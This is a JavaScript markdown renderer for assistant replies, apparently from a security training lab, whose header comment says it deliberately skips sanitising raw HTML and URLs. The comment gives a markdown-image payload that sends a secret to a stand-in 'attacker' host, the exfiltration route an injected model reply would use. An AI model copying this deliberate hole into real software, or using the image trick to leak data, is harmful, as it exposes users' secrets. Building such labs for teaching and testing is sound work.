/* A small markdown renderer for assistant replies.
 *
 * READ THIS BEFORE "FIXING" IT.
 *
 * It does not sanitise. Raw HTML in a reply is passed through, and image and
 * link URLs are used exactly as the model wrote them, with no scheme or host
 * filtering. That is deliberate and load-bearing: the exfiltration lab later
 * in this series needs `![x](http://attacker/?q=<secret>)` in a reply to cause
 * the browser to make that request. Sanitising here silently removes a lab.
 *
 * It is intentionally tiny and dependency-free so the container stays offline.
 */
(function (global) {
  "use strict";

  function inline(text) {
    return text
      .replace(/!\[([^\]]*)\]\(([^)\s]+)(?:\s+"([^"]*)")?\)/g,
        (_, alt, src, title) => `<img src="${src}" alt="${alt}"${title ? ` title="${title}"` : ""}>`)
      .replace(/\[([^\]]+)\]\(([^)\s]+)(?:\s+"([^"]*)")?\)/g,
        (_, label, href, title) => `<a href="${href}"${title ? ` title="${title}"` : ""}>${label}</a>`)
      .replace(/`([^`]+)`/g, "<code>$1</code>")
      .replace(/(\*\*|__)(?=\S)([\s\S]*?\S)\1/g, "<strong>$2</strong>")
      .replace(/(^|[\s(])(\*|_)(?=\S)([^*_]*?\S)\2/g, "$1<em>$3</em>");
  }

  function renderBlock(block) {
    if (/^\u0000FENCE\d+\u0000$/.test(block)) return block;
    const lines = block.split("\n");
    const heading = /^(#{1,6})\s+(.*)$/.exec(lines[0]);
    if (heading) {
      const level = Math.min(heading[1].length + 2, 6);
      return `<h${level}>${inline(heading[2])}</h${level}>`;
    }
    if (lines.every((line) => /^\s*>/.test(line))) {
      const quoted = lines.map((line) => line.replace(/^\s*>\s?/, "")).join("\n");
      return `<blockquote>${renderBlock(quoted)}</blockquote>`;
    }
    if (lines.every((line) => /^\s*[-*+]\s+/.test(line))) {
      const items = lines.map((line) => `<li>${inline(line.replace(/^\s*[-*+]\s+/, ""))}</li>`);
      return `<ul>${items.join("")}</ul>`;
    }
    if (lines.every((line) => /^\s*\d+[.)]\s+/.test(line))) {
      const items = lines.map((line) => `<li>${inline(line.replace(/^\s*\d+[.)]\s+/, ""))}</li>`);
      return `<ol>${items.join("")}</ol>`;
    }
    if (/^\s*([-*_])\s*\1\s*\1[\s\S]*$/.test(block) && block.trim().length <= 6) {
      return "<hr>";
    }
    return `<p>${inline(lines.join("\n")).replace(/\n/g, "<br>")}</p>`;
  }

  /** Render markdown to HTML. Unsanitised, on purpose. */
  function render(markdown) {
    const source = String(markdown == null ? "" : markdown).replace(/\r\n?/g, "\n");
    const fences = [];
    const withoutFences = source.replace(/```([\w-]*)\n?([\s\S]*?)```/g, (_, lang, code) => {
      const escaped = code.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
      const cls = lang ? ` class="language-${lang}"` : "";
      fences.push(`<pre><code${cls}>${escaped}</code></pre>`);
      return `\u0000FENCE${fences.length - 1}\u0000`;
    });

    const html = withoutFences
      .split(/\n{2,}/)
      .map((block) => block.trim())
      .filter(Boolean)
      .map(renderBlock)
      .join("\n");

    return html.replace(/\u0000FENCE(\d+)\u0000/g, (_, index) => fences[Number(index)]);
  }

  global.labMarkdown = { render };
})(window);
